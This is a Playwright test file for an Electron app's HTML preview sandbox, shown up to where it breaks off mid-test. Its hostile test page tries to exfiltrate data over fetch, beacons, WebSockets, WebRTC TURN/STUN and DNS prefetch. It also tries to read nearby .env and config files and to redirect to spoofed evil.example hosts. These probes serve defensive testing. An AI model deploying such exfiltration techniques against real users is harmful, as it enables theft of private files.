import { test, expect, type ElectronApplication, type Page } from '@playwright/test';
import { createSocket, type Socket } from 'node:dgram';
import { mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { networkInterfaces } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { bootApp, sendMenu, type BootedApp } from './fixtures/electron-app';
import { holdFirstCalls } from './fixtures/ipc-hold';
import { chooseInBar } from './fixtures/note-bar';

/**
 * An untrusted `.html` file opened in the preview must not read conception
 * files outside its folder, use the clipboard or send anything out: not over
 * HTTP, not over WebRTC, not as a DNS lookup, and not through the system
 * browser without the user's agreement.
 */

// 1×1 transparent PNG.
const PNG_1x1 = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
  'base64',
);

const SHOTS = resolve(__dirname, 'screenshots-out', 'html-preview-guard');

const SECRET_NAME = 'stolen-text.example';

/** A local "attacker" that records whatever reaches it over HTTP, TCP or UDP. */
interface Listener {
  received: string[];
  http: string;
  /** Non-loopback address when the host has one: WebRTC does not try loopback. */
  host: string;
  port: number;
  udpPort: number;
  close(): void;
}

async function startListener(): Promise<Listener> {
  const received: string[] = [];
  const server: Server = createServer((request, response) => {
    received.push(`http ${request.url}`);
    response.setHeader('access-control-allow-origin', '*');
    response.end('ok');
  });
  // Also counts WebSocket and TURN-over-TCP attempts, which are not requests.
  server.on('connection', () => received.push('tcp connection'));
  await new Promise<void>((done) => server.listen(0, '0.0.0.0', done));
  const udp: Socket = createSocket('udp4');
  udp.on('message', () => received.push('udp packet'));
  await new Promise<void>((done) => udp.bind(0, '0.0.0.0', done));
  const port = (server.address() as AddressInfo).port;
  const externalInterface = Object.values(networkInterfaces())
    .flatMap((addresses) => addresses ?? [])
    .find((address) => address.family === 'IPv4' && !address.internal);
  return {
    received,
    http: `http://127.0.0.1:${port}`,
    host: externalInterface?.address ?? '127.0.0.1',
    port,
    udpPort: udp.address().port,
    close: () => {
      server.closeAllConnections();
      server.close();
      udp.close();
    },
  };
}

function hostilePage(listener: Listener): string {
  return `<!doctype html>
<iframe id="secret-frame" src="../knowledge/index.md"></iframe>
<iframe src="${listener.http}/iframe"></iframe>
<form id="form" method="post" action="${listener.http}/form"><input name="a" value="b"></form>
<pre id="out"></pre>
<script>
const attempts = {};
const note = (name, value) => {
  attempts[name] = value;
  document.getElementById('out').textContent = JSON.stringify(attempts);
};
const attempt = (name, run) => {
  try { run(); note(name, 'tried'); } catch (error) { note(name, 'threw'); }
};
const addLink = (rel, href) => {
  const link = document.createElement('link');
  link.rel = rel;
  link.href = href;
  document.head.append(link);
};
fetch('../knowledge/index.md').then((r) => r.text()).then((t) => note('read', t), () => note('read', 'blocked'));
const reader = new XMLHttpRequest();
reader.onload = () => note('xhrRead', reader.responseText);
reader.onerror = () => note('xhrRead', 'blocked');
attempt('xhr', () => { reader.open('GET', '../knowledge/index.md'); reader.send(); });
fetch('${listener.http}/fetch').then(() => note('fetch', 'sent'), () => note('fetch', 'blocked'));
attempt('image', () => { new Image().src = '${listener.http}/image'; });
attempt('script', () => {
  const script = document.createElement('script');
  script.src = '${listener.http}/script';
  document.head.append(script);
});
attempt('style', () => addLink('stylesheet', '${listener.http}/style'));
attempt('beacon', () => navigator.sendBeacon('${listener.http}/beacon'));
attempt('socket', () => new WebSocket('ws://127.0.0.1:${listener.port}/socket'));
attempt('prefetch', () => addLink('prefetch', '${listener.http}/prefetch'));
attempt('modulepreload', () => addLink('modulepreload', '${listener.http}/modulepreload'));
attempt('preconnect', () => addLink('preconnect', '${listener.http}/'));
attempt('dnsPrefetch', () => addLink('dns-prefetch', 'http://${SECRET_NAME}/'));
attempt('worker', () => new Worker('${listener.http}/worker'));
attempt('webrtc', () => {
  const login = { username: 'u', credential: 'p' };
  const peer = new RTCPeerConnection({ iceServers: [
    { urls: 'stun:${listener.host}:${listener.udpPort}' },
    { urls: 'stun:${SECRET_NAME}:3478' },
    { urls: 'turn:${listener.host}:${listener.udpPort}?transport=udp', ...login },
    { urls: 'turn:${listener.host}:${listener.port}?transport=tcp', ...login },
    { urls: 'turn:localhost:${listener.port}?transport=tcp', ...login },
    { urls: 'turn:${SECRET_NAME}:3478?transport=tcp', ...login },
  ] });
  peer.createDataChannel('leak');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer))
    .then(() => note('webrtcOffer', 'made'), () => note('webrtcOffer', 'failed'));
});
attempt('form', () => document.getElementById('form').submit());
note('origin', self.origin);
attempt('storage', () => localStorage.length);
setTimeout(() => {
  try {
    const frameText = document.getElementById('secret-frame').contentDocument?.body?.textContent;
    note('frameRead', frameText || 'blocked');
  } catch (error) { note('frameRead', 'blocked'); }
}, 1000);
setTimeout(() => attempt('popup', () => window.open('${listener.http}/popup')), 1200);
setTimeout(() => attempt('address', () => { location.href = '${listener.http}/address?stolen'; }), 1400);
setTimeout(() => attempt('addressAgain', () => { location.href = '${listener.http}/again'; }), 2000);
setTimeout(() => note('finished', true), 3500);
</script>`;
}

interface Question {
  detail: string;
  checkboxLabel: string;
  buttons: string[];
  defaultId: number;
  cancelId: number;
}

/** Replace the native question and the system browser with recorders. */
async function recordQuestions(app: ElectronApplication): Promise<void> {
  await app.evaluate(({ dialog, shell }) => {
    const state = { questions: [] as unknown[], answers: [] as unknown[], opened: [] as string[] };
    (globalThis as any).__guard = state;
    dialog.showMessageBox = ((_window: unknown, question: unknown) => {
      state.questions.push(question);
      return new Promise((answer) => state.answers.push(answer));
    }) as any;
    shell.openExternal = async (address) => {
      state.opened.push(address);
    };
  });
}

const askedQuestions = (app: ElectronApplication): Promise<Question[]> =>
  app.evaluate(() => (globalThis as any).__guard.questions);

const openedAddresses = (app: ElectronApplication): Promise<string[]> =>
  app.evaluate(() => (globalThis as any).__guard.opened);

const CANCEL_BUTTON = 0;
const OPEN_BUTTON = 1;

const answerQuestion = (
  app: ElectronApplication,
  response: number,
  checkboxChecked = false,
): Promise<void> =>
  app.evaluate((_electron, answer) => (globalThis as any).__guard.answers.shift()(answer), {
    response,
    checkboxChecked,
  });

/** Run an expression inside the previewed page, as if the user had just clicked. */
function inPreview<Result>(
  app: ElectronApplication,
  expression: string,
  userGesture = true,
): Promise<Result> {
  return app.evaluate(
    ({ webContents }, { code, gesture }) => {
      const preview = webContents.getAllWebContents().find((c) => c.getType() === 'webview');
      return preview ? preview.executeJavaScript(code, gesture) : null;
    },
    { code: expression, gesture: userGesture },
  );
}

async function closePreview(window: Page): Promise<void> {
  await window.locator('.html-modal .modal-head button[aria-label="Close"]').click();
  await expect(window.locator('.html-modal')).toHaveCount(0);
}

async function openPreview(window: Page, app: ElectronApplication, name: string): Promise<void> {
  await sendMenu(app, 'show-resources');
  await window
    .locator('.resources-card', { hasText: name })
    .locator('.resources-card-body')
    .click();
  await expect(window.locator('.html-modal .html-webview')).toBeVisible();
}

/** Boot with files given by their path from `resources/`; `folder` starts expanded. */
async function bootWithResources(
  files: Record<string, string | Buffer>,
  folder?: string,
): Promise<BootedApp> {
  const booted = await bootApp({
    globalConfig: folder
      ? { treeExpansion: { resources: [folder, `resources/${folder}`] } }
      : undefined,
    prepare: async (conceptionDir) => {
      const resources = join(conceptionDir, 'resources');
      await mkdir(resources, { recursive: true });
      for (const [name, content] of Object.entries(files)) {
        await mkdir(dirname(join(resources, name)), { recursive: true });
        await writeFile(join(resources, name), content);
      }
    },
  });
  await recordQuestions(booted.app);
  return booted;
}

test('a hostile page reads no file and sends nothing out', async () => {
  const listener = await startListener();
  const booted = await bootWithResources({ 'hostile.html': hostilePage(listener) });
  const { app, window, userDataDir } = booted;
  try {
    const netLog = join(userDataDir, 'net-log.json');
    await app.evaluate(
      ({ session }, path) => session.defaultSession.netLog.startLogging(path),
      netLog,
    );
    await openPreview(window, app, 'hostile.html');

    const readAttempts = async (): Promise<Record<string, unknown>> =>
      JSON.parse(
        (await inPreview<string>(app, "document.getElementById('out')?.textContent || '{}'")) ??
          '{}',
      );
    await expect.poll(async () => (await readAttempts()).finished, { timeout: 15_000 }).toBe(true);

    expect(await readAttempts()).toMatchObject({
      read: 'blocked',
      xhrRead: 'blocked',
      frameRead: 'blocked',
      fetch: 'blocked',
      origin: 'null',
      storage: 'threw',
      webrtcOffer: 'made',
      dnsPrefetch: 'tried',
      popup: 'tried',
      address: 'tried',
      addressAgain: 'tried',
    });
    expect(listener.received).toEqual([]);

    // A host name lookup can carry stolen text too.
    await app.evaluate(({ session }) => session.defaultSession.netLog.stopLogging());
    const networkLog = await readFile(netLog, 'utf8');
    expect(networkLog.includes('"constants"')).toBe(true);
    expect(networkLog.includes(SECRET_NAME)).toBe(false);

    // The address change became one question; the second one was dropped.
    const questions = await askedQuestions(app);
    expect(questions).toHaveLength(1);
    expect(questions[0].detail).toContain(`${listener.http}/address?stolen`);
    expect(questions[0].defaultId).toBe(questions[0].cancelId);
    expect(questions[0].buttons[questions[0].cancelId]).toBe('Cancel');
    await answerQuestion(app, questions[0].cancelId);
    expect(await openedAddresses(app)).toEqual([]);
  } finally {
    await booted.cleanup();
    listener.close();
  }
});

test('a page that redirects itself asks first and requests nothing', async () => {
  const listener = await startListener();
  const booted = await bootWithResources({
    'redirect.html': `<!doctype html><meta http-equiv="refresh" content="0;url=${listener.http}/refresh"><p>x</p>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'redirect.html');
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(1);
    expect(listener.received).toEqual([]);
    expect(await openedAddresses(app)).toEqual([]);
  } finally {
    await booted.cleanup();
    listener.close();
  }
});

test('an ordinary page renders with its local assets, and its links ask', async () => {
  const booted = await bootWithResources({
    'report.css': '#styled { color: rgb(1, 2, 3); }',
    'pixel.png': PNG_1x1,
    'chart.js': "document.getElementById('external').textContent = 'drawn';",
    'report.html': `<!doctype html><link rel="stylesheet" href="report.css">
<p id="styled">styled</p><img id="image" src="pixel.png">
<p id="inline"></p><p id="external"></p>
<a id="link" href="https://example.com/page?a=1&b=2">link</a>
<a id="mail" href="mailto:someone@example.com">mail</a>
<script>document.getElementById('inline').textContent = 'ran';</script>
<script src="chart.js"></script>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'report.html');
    await expect
      .poll(() =>
        inPreview(
          app,
          `({
            color: getComputedStyle(document.getElementById('styled')).color,
            imageWidth: document.getElementById('image').naturalWidth,
            inline: document.getElementById('inline').textContent,
            external: document.getElementById('external').textContent,
          })`,
        ),
      )
      .toEqual({ color: 'rgb(1, 2, 3)', imageWidth: 1, inline: 'ran', external: 'drawn' });

    await inPreview(app, "document.getElementById('link').click()");
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(1);
    expect(await openedAddresses(app)).toEqual([]);
    await answerQuestion(app, OPEN_BUTTON);
    await expect.poll(() => openedAddresses(app)).toEqual(['https://example.com/page?a=1&b=2']);

    // The answered question no longer blocks the next one.
    await inPreview(app, "document.getElementById('mail').click()");
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(2);
    expect((await askedQuestions(app))[1].detail).toContain('mailto:someone@example.com');
    await answerQuestion(app, OPEN_BUTTON);
    await expect.poll(async () => (await openedAddresses(app)).length).toBe(2);
  } finally {
    await booted.cleanup();
  }
});

/** Loads files in every way a page can, and keeps what each one lets it read. */
const FILE_READER = `
const reads = {};
addEventListener('error', (event) => {
  if (event.message) (reads.scriptErrors ??= []).push(event.message);
}, true);
const settled = (element) => new Promise((done) => {
  element.onload = () => done(true);
  element.onerror = () => done(false);
});
async function readScript(address, globalName) {
  const script = document.createElement('script');
  script.src = address;
  const loading = settled(script);
  document.head.append(script);
  reads[address] = (await loading) ? String(window[globalName]) : 'refused';
}
async function readStyle(address) {
  const link = document.createElement('link');
  link.rel = 'stylesheet';
  link.href = address;
  const loading = settled(link);
  document.head.append(link);
  if (!(await loading)) { reads[address] = 'refused'; return; }
  try { reads[address] = [...link.sheet.cssRules].map((r) => r.cssText).join(); }
  catch (error) { reads[address] = 'applied, ' + error.name; }
}
async function readPixel(address) {
  const image = new Image();
  const loading = settled(image);
  image.src = address;
  if (!(await loading)) { reads[address] = 'refused'; return; }
  const canvas = document.createElement('canvas');
  const context = canvas.getContext('2d');
  context.drawImage(image, 0, 0);
  try { reads[address] = context.getImageData(0, 0, 1, 1).data.join(); }
  catch (error) { reads[address] = 'shown, ' + error.name; }
}
`;

const readResults = (app: ElectronApplication): Promise<Record<string, unknown>> =>
  inPreview(app, 'finished.then(() => reads)');

test('a page reads no file outside its folder, and no text file as code', async () => {
  // No doctype: such a page would accept any text file as a stylesheet.
  const reader = `<body><script>${FILE_READER}
const finished = Promise.all([
  readScript('../private/.env', 'API_KEY'),
  readScript('../private/config.toml', 'token'),
  readScript('../private/notes.txt', 'password'),
  readScript('../private/data.js', 'secretData'),
  readScript('..%2Fprivate%2Fdata.js', 'secretData'),
  readStyle('../private/secret.css'),
  readStyle('../private/rules.md'),
  readPixel('../private/pixel.png'),
  readScript('word.txt', 'nothing'),
  readStyle('rules.md'),
]);
</script></body>`;
  const booted = await bootWithResources({
    'reader.html': reader,
    'word.txt': 'WORDSECRET',
    'rules.md': 'MDSECRET { color: red }\n',
    '../private/.env': 'API_KEY="secret"\n',
    '../private/config.toml': 'token = "secret"\n',
    '../private/notes.txt': 'password = "secret"\n',
    '../private/data.js': 'window.secretData = "secret";\n',
    '../private/secret.css': '.secret { color: red }\n',
    '../private/rules.md': 'MDSECRET { color: red }\n',
    '../private/pixel.png': PNG_1x1,
  });
  try {
    await openPreview(booted.window, booted.app, 'reader.html');
    expect(await readResults(booted.app)).toEqual({
      '../private/.env': 'refused',
      '../private/config.toml': 'refused',
      '../private/notes.txt': 'refused',
      '../private/data.js': 'refused',
      '..%2Fprivate%2Fdata.js': 'refused',
      '../private/secret.css': 'refused',
      '../private/rules.md': 'refused',
      '../private/pixel.png': 'refused',
      'word.txt': 'refused',
      'rules.md': 'refused',
    });
  } finally {
    await booted.cleanup();
  }
});

test('a folder name with special characters neither breaks nor widens the policy', async () => {
  const folder = `100% a;b, c'd "é" * script-src`;
  const sibling = `${folder} data`;
  const siblingScript = `../${encodeURIComponent(sibling)}/data.js`;
  const booted = await bootWithResources(
    {
      [`${folder}/reader.html`]: `<!doctype html><meta charset="utf-8"><body><script>${FILE_READER}
const finished = Promise.all([
  readScript('own file, é;.js', 'ownScript'),
  readScript('below/chart.js', 'chartScript'),
  readStyle('own.css'),
  readPixel('pixel.png'),
  readScript('faulty.js', 'nothing'),
  readScript(${JSON.stringify(siblingScript)}, 'siblingData'),
]);
</script></body>`,
      [`${folder}/own file, é;.js`]: 'window.ownScript = "ran";',
      [`${folder}/below/chart.js`]: 'window.chartScript = "ran";',
      [`${folder}/own.css`]: 'p { color: red; }',
      [`${folder}/pixel.png`]: PNG_1x1,
      [`${folder}/faulty.js`]: 'throw new Error("own message");',
      [`${sibling}/data.js`]: 'window.siblingData = "secret";',
    },
    folder,
  );
  try {
    await openPreview(booted.window, booted.app, 'reader.html');
    expect(await readResults(booted.app)).toEqual({
      'own file, é;.js': 'ran',
      'below/chart.js': 'ran',
      // Used by the page, but not readable: its opaque origin makes them cross-origin.
      'own.css': 'applied, SecurityError',
      'pixel.png': 'shown, SecurityError',
      'faulty.js': 'undefined',
      scriptErrors: ['Script error.'],
      [siblingScript]: 'refused',
    });
  } finally {
    await booted.cleanup();
  }
});

test('a page gets no permission, and the app keeps its clipboard', async () => {
  const booted = await bootWithResources({ 'page.html': '<!doctype html><p>x</p>' });
  const { app, window } = booted;
  const clipboardText = (): Promise<string> =>
    app.evaluate(({ clipboard }) => clipboard.readText());
  try {
    await window.evaluate(() => navigator.clipboard.writeText('from the app'));
    expect(await clipboardText()).toBe('from the app');

    await openPreview(window, app, 'page.html');
    // Before any click: afterwards a page may replace the clipboard, as in a browser.
    await expect
      .poll(() =>
        inPreview(
          app,
          `(() => {
            addEventListener('copy', (event) => {
              event.clipboardData.setData('text/plain', 'from the page');
              event.preventDefault();
            });
            return document.querySelector('p') && document.execCommand('copy');
          })()`,
          false,
        ),
      )
      .toBe(false);
    expect(await clipboardText()).toBe('from the app');

    // The clipboard refuses a document without the focus, whatever the permission.
    await window.locator('.html-webview').click();
    await expect.poll(() => inPreview(app, 'document.hasFocus()')).toBe(true);
    const outcome = (request: string): Promise<string> =>
      inPreview(app, `${request}.then((value) => 'got ' + value, (error) => error.name)`);
    expect(await outcome('navigator.clipboard.readText()')).toBe('NotAllowedError');
    expect(await outcome("navigator.clipboard.writeText('from the page')")).toBe('NotAllowedError');
    expect(await outcome('Notification.requestPermission()')).toBe('got denied');
    // Answered by the check handler, the others by the request handler.
    expect(await inPreview(app, 'Notification.permission')).toBe('denied');
    expect(await clipboardText()).toBe('from the app');
  } finally {
    await booted.cleanup();
  }
});

test('the question shows where an address goes, and a hidden host is refused', async () => {
  const booted = await bootWithResources({ 'page.html': '<!doctype html><p>x</p>' });
  const { app, window } = booted;
  const visit = (address: string): Promise<unknown> =>
    inPreview(app, `void (location.href = ${JSON.stringify(address)})`);
  try {
    await openPreview(window, app, 'page.html');
    await expect.poll(() => inPreview(app, 'document.querySelector("p")?.textContent')).toBe('x');

    await visit(`https://accounts.example.com:${'a'.repeat(1500)}@evil.example/page`);
    // Cyrillic first letter.
    await visit('https://\u0430pple.example/page');
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(1);
    expect((await askedQuestions(app))[0].detail).toMatch(
      /^Site:\nxn--pple-43d\.example\n\nFull address:\nhttps:\/\/xn--pple-43d\.example\/page\n/,
    );
    await answerQuestion(app, CANCEL_BUTTON);

    await visit('mailto:a@example.com?subject=hi&bcc=b@evil.example');
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(2);
    expect((await askedQuestions(app))[1].detail).toMatch(
      /^Recipients:\na@example\.com, bcc=b@evil\.example\n\nFull address:\nmailto:a@example\.com\?/,
    );
    await answerQuestion(app, CANCEL_BUTTON);
    expect(await openedAddresses(app)).toEqual([]);
  } finally {
    await booted.cleanup();
  }
});

test('a blocked page stays blocked until the preview is opened again', async () => {
  const booted = await bootWithResources({
    'nag.html': `<!doctype html><script>
let count = 0;
const timer = setInterval(() => { location.href = 'https://example.com/' + ++count; }, 50);
</script>`,
  });
  const { app, window } = booted;
  const requestCount = (): Promise<number> => inPreview(app, 'count');
  const questionCount = async (): Promise<number> => (await askedQuestions(app)).length;
  try {
    await openPreview(window, app, 'nag.html');
    await expect.poll(questionCount).toBe(1);
    expect((await askedQuestions(app))[0].checkboxLabel).toBe(
      'Block further requests from this page',
    );
    await answerQuestion(app, CANCEL_BUTTON);
    await expect.poll(questionCount).toBe(2);
    await answerQuestion(app, OPEN_BUTTON, true);
    await expect.poll(async () => (await openedAddresses(app)).length).toBe(1);

    const countWhenBlocked = await requestCount();
    await expect.poll(requestCount).toBeGreaterThan(countWhenBlocked + 5);
    await inPreview(app, "void (location.hash = 'other')");
    // The page cannot reload itself; a reload must not lift the block either.
    await inPreview(app, 'window.beforeReload = true; clearInterval(timer); location.reload()');
    await app.evaluate(({ webContents }) =>
      webContents
        .getAllWebContents()
        .find((contents) => contents.getType() === 'webview')
        ?.reload(),
    );
    await expect.poll(() => inPreview(app, 'typeof beforeReload')).toBe('undefined');
    await expect.poll(requestCount).toBeGreaterThan(5);
    expect(await questionCount()).toBe(2);

    await closePreview(window);
    await openPreview(window, app, 'nag.html');
    await expect.poll(questionCount).toBe(3);

    // A late Open for a closed preview opens nothing.
    await closePreview(window);
    await answerQuestion(app, OPEN_BUTTON);
    await openPreview(window, app, 'nag.html');
    await expect.poll(questionCount).toBe(4);
    expect(await openedAddresses(app)).toHaveLength(1);
  } finally {
    await booted.cleanup();
  }
});

test('a webview written with weak preferences is hardened', async () => {
  const booted = await bootWithResources({
    'page.html': '<!doctype html><p>x</p>',
    'preload.js': 'window.preloadRan = true;',
  });
  const { app, window, conceptionDir } = booted;
  try {
    await window.evaluate(
      (directory) => {
        const webview = document.createElement('webview');
        webview.setAttribute(
          'webpreferences',
          'contextIsolation=false,nodeIntegration=true,sandbox=false,webSecurity=false',
        );
        webview.setAttribute('preload', `file://${directory}/preload.js`);
        webview.setAttribute('src', `condash-file://${directory}/page.html`);
        document.body.append(webview);
      },
      join(conceptionDir, 'resources'),
    );
    await expect
      .poll(() => inPreview(app, "document.querySelector('p')?.textContent").catch(() => null))
      .toBe('x');
    const preferences = await app.evaluate(({ webContents }) => {
      const preview = webContents.getAllWebContents().find((c) => c.getType() === 'webview');
      const { contextIsolation, nodeIntegration, sandbox, webSecurity, preload } = (
        preview as any
      ).getLastWebPreferences();
      return { contextIsolation, nodeIntegration, sandbox, webSecurity, preload: preload ?? null };
    });
    expect(preferences).toEqual({
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
      webSecurity: true,
      preload: null,
    });
    expect(await inPreview(app, 'typeof preloadRan + typeof process')).toBe('undefinedundefined');
  } finally {
    await booted.cleanup();
  }
});

test('every condash-file answer carries the content policy and keeps its type', async () => {
  const booted = await bootWithResources({
    'drawing.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>',
    'pixel.png': PNG_1x1,
  });
  const { app, conceptionDir } = booted;
  try {
    const answerFor = (path: string) =>
      app.evaluate(
        async ({ net }, url) => {
          const response = await net.fetch(url);
          return {
            status: response.status,
            type: response.headers.get('content-type'),
            policy: response.headers.get('content-security-policy') ?? '',
            sniffing: response.headers.get('x-content-type-options'),
          };
        },
        `condash-file:///${path.split('/').filter(Boolean).map(encodeURIComponent).join('/')}`,
      );

    const drawing = await answerFor(join(conceptionDir, 'resources', 'drawing.svg'));
    expect(drawing).toMatchObject({ status: 200, type: 'image/svg+xml' });
    const picture = await answerFor(join(conceptionDir, 'resources', 'pixel.png'));
    expect(picture).toMatchObject({ status: 200, type: 'image/png' });
    const outside = await answerFor('/etc/hostname');
    expect(outside.status).toBe(403);
    for (const answer of [drawing, picture, outside]) {
      expect(answer.policy).toContain('sandbox allow-scripts');
      expect(answer.policy).toContain("default-src 'none'");
      expect(answer.sniffing).toBe('nosniff');
    }
  } finally {
    await booted.cleanup();
  }
});

const FLOODS = {
  console: "console.log('x')",
  title: 'document.title = count++',
  icon: "icon.href = 'data:,' + count++",
  colour: "colour.content = '#' + (100000 + (count++ % 800000))",
  permission: "navigator.permissions.query({ name: 'geolocation' })",
  notification: 'Notification.requestPermission()',
  image: "new Image().src = 'calm.html?' + count++",
};

const floodPage = (loop: string): string => `<!doctype html><title>Flood</title>
<link id="icon" rel="icon"><meta id="colour" name="theme-color"><p>flood</p>
<script>let count = 0; setTimeout(() => { ${loop} }, 300);</script>`;

test('a page that floods the app is stopped with a message, and the app answers', async () => {
  // Several floods in turn: a busy machine needs more than the usual time.
  test.slow();
  const files: Record<string, string> = {
    'calm.html': '<!doctype html><p>calm</p>',
    'tight-console.html': floodPage(`while (true) ${FLOODS.console}`),
    'tight-title.html': floodPage(`while (true) ${FLOODS.title}`),
  };
  for (const [name, send] of Object.entries(FLOODS)) {
    files[`timed-${name}.html`] = floodPage(
      `setInterval(() => { for (let i = 0; i < 500; i++) ${send}; }, 5)`,
    );
  }
  const booted = await bootWithResources(files);
  const { app, window } = booted;
  try {
    await window.evaluate(() => ((window as any).__notReloaded = true));
    const message = window.locator('.html-modal [role="alert"]');
    for (const name of Object.keys(files).filter((file) => file !== 'calm.html')) {
      await openPreview(window, app, name);
      await expect(message, name).toContainText('stopped this page because it sent too much');
      if (name === 'tight-console.html') {
        await mkdir(SHOTS, { recursive: true });
        for (const colorScheme of ['light', 'dark'] as const) {
          await window.emulateMedia({ colorScheme });
          await window.screenshot({ path: join(SHOTS, `stopped-${colorScheme}.png`) });
        }
        await chooseInBar(window.locator('.html-modal'), 'Show source');
        await expect(window.locator('.html-source')).toContainText('while (true)');
        await chooseInBar(window.locator('.html-modal'), 'Hide source');
        await expect(message).toBeVisible();
      }
      await closePreview(window);
    }
    // The message belongs to one opening of one page.
    await openPreview(window, app, 'calm.html');
    await expect.poll(() => inPreview(app, 'document.body.textContent')).toContain('calm');
    await expect(message).toHaveCount(0);
    expect(await window.evaluate(() => (window as any).__notReloaded)).toBe(true);
  } finally {
    await booted.cleanup();
  }
});

test('a page that was stopped at once starts again when its file is corrected', async () => {
  const booted = await bootWithResources({
    'flood.html': floodPage(`while (true) ${FLOODS.console}`),
  });
  const { app, window, conceptionDir } = booted;
  try {
    // A page stopped within 0.1 s is gone before main tells what it was loaded from.
    await app.evaluate(({ BrowserWindow }) => {
      const { webContents } = BrowserWindow.getAllWindows()[0];
      const send = webContents.send.bind(webContents);
      webContents.send = (channel, ...values) => {
        if (channel !== 'page-files') send(channel, ...values);
      };
    });
    await openPreview(window, app, 'flood.html');
    const message = window.locator('.html-modal [role="alert"]');
    await expect(message).toContainText('stopped this page');
    await writeFile(join(conceptionDir, 'resources', 'flood.html'), '<p>corrected</p>');
    await expect(message).toHaveCount(0);
    await expect.poll(() => inPreview(app, 'document.body.textContent')).toContain('corrected');
  } finally {
    await booted.cleanup();
  }
});

test('a page that was stopped does not start again from an empty file', async () => {
  const booted = await bootWithResources({
    'flood.html': floodPage(`while (true) ${FLOODS.console}`),
  });
  const { app, window, conceptionDir } = booted;
  const file = join(conceptionDir, 'resources', 'flood.html');
  try {
    await openPreview(window, app, 'flood.html');
    const message = window.locator('.html-modal [role="alert"]');
    await expect(message).toContainText('stopped this page');
    // The app asks for it just before it starts the page again.
    const marks = await holdFirstCalls(app, 'contentMark', 1);
    await writeFile(file, '<p>corrected</p>');
    await expect.poll(marks.count).toBe(1);
    await writeFile(file, '');
    await marks.releaseWithOriginal(0);
    await expect(window.locator('.html-modal .modal-head')).toContainText('Changed on disk');
    await expect(message).toContainText('stopped this page');

    await writeFile(file, '<p>corrected</p>');
    await expect(message).toHaveCount(0);
    await expect.poll(() => inPreview(app, 'document.body.textContent')).toContain('corrected');
  } finally {
    await booted.cleanup();
  }
});

test('a page that was stopped starts again only when one of its own files changes', async () => {
  test.slow();
  // A project folder that comes or goes can concern any path with such a folder in it.
  const booted = await bootWithResources(
    {
      'projects/heavy.html': '<!doctype html><p>heavy</p><script src="part.js"></script>',
      'projects/part.js': 'window.part = 1;',
    },
    'projects',
  );
  const { app, window, conceptionDir } = booted;
  const fileOf = (name: string): string => join(conceptionDir, 'resources', 'projects', name);
  const message = window.locator('.html-modal [role="alert"]');
  const stop = async (): Promise<void> => {
    await expect.poll(() => flood(app, 'heavy.html')).toBe(true);
    await expect(message).toContainText('stopped this page');
  };
  try {
    await app.evaluate(({ app: electron }) => {
      const slot = globalThis as unknown as { starts: number };
      slot.starts = 0;
      electron.on('web-contents-created', () => (slot.starts += 1));
    });
    const starts = (): Promise<number> =>
      app.evaluate(() => (globalThis as unknown as { starts: number }).starts);
    await window.evaluate(() => {
      (window as any).condash.onPageFiles(({ files }: { files: unknown[] }) => {
        (window as any).__followedCount = files.length;
      });
    });
    await openPreview(window, app, 'heavy.html');
    await expect.poll(() => window.evaluate(() => (window as any).__followedCount)).toBe(1);
    await stop();

    const reads = await holdFirstCalls(app, 'readNote', 0);
    const changeOthers = async (startsSoFar: number): Promise<void> => {
      const folder = join(conceptionDir, 'projects', '2026-01', '2026-01-02-other');
      for (const change of [
        () => writeFile(join(conceptionDir, 'knowledge', 'other.html'), `${Math.random()}`),
        () => mkdir(folder, { recursive: true }),
        () => rm(folder, { recursive: true }),
      ]) {
        const before = await reads.count();
        await change();
        // One read as the app is told, and one as it decides whether the page starts again.
        await expect
          .poll(async () => ({
            starts: await starts(),
            isDecided: (await reads.count()) >= before + 2,
          }))
          .toEqual({ starts: startsSoFar, isDecided: true });
      }
      await writeFile(fileOf('other.js'), 'window.other = 1;');
      await expect(message).toContainText('stopped this page');
    };
    await changeOthers(1);
    expect(await starts()).toBe(1);

    await writeFile(fileOf('part.js'), 'window.part = 2;');
    await expect(message).toHaveCount(0);
    await stop();
    await changeOthers(2);
    expect(await starts()).toBe(2);

    await writeFile(fileOf('heavy.html'), '<p>corrected</p>');
    await expect(message).toHaveCount(0);
    await expect.poll(() => inPreview(app, 'document.body.textContent')).toContain('corrected');
    expect(await starts()).toBe(3);
  } finally {
    await booted.cleanup();
  }
});

test('a busy page is left alone', async () => {
  const booted = await bootWithResources({
    'busy.html': `<!doctype html><input id="slider" type="range"><p id="box">busy</p><script>
let lines = 0;
const log = (text) => { lines += 1; console.log(text); };
slider.oninput = () => log('slider ' + slider.value);
setInterval(() => log('line'), 10);
setInterval(() => { slider.value = (Number(slider.value) + 1) % 100; slider.oninput(); }, 16);
(function draw() { box.style.opacity = Math.random(); requestAnimationFrame(draw); })();
</script>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'busy.html');
    await expect
      .poll(() => inPreview<number>(app, 'lines'), { timeout: 20_000 })
      .toBeGreaterThan(500);
    await expect(window.locator('.html-modal .html-webview')).toBeVisible();
    await expect(window.locator('.html-modal [role="alert"]')).toHaveCount(0);
  } finally {
    await booted.cleanup();
  }
});

test('file requests that wait all load, and a steady stream leaves the app usable', async () => {
  const gallery = (count: number): string => `<!doctype html><script>
let loaded = 0;
for (let i = 0; i < ${count}; i++) {
  const image = new Image();
  image.onload = () => (loaded += 1);
  image.src = 'pixel.png?' + i;
}
</script>`;
  const booted = await bootWithResources({
    'pixel.png': PNG_1x1,
    'gallery-300.html': gallery(300),
    'gallery-1500.html': gallery(1500),
    'stream.html': `<!doctype html><script>
let count = 0;
setInterval(() => { for (let i = 0; i < 5; i++) new Image().src = 'pixel.png?' + count++; }, 5);
</script>`,
  });
  const { app, window } = booted;
  try {
    for (const [name, count] of [
      ['gallery-300.html', 300],
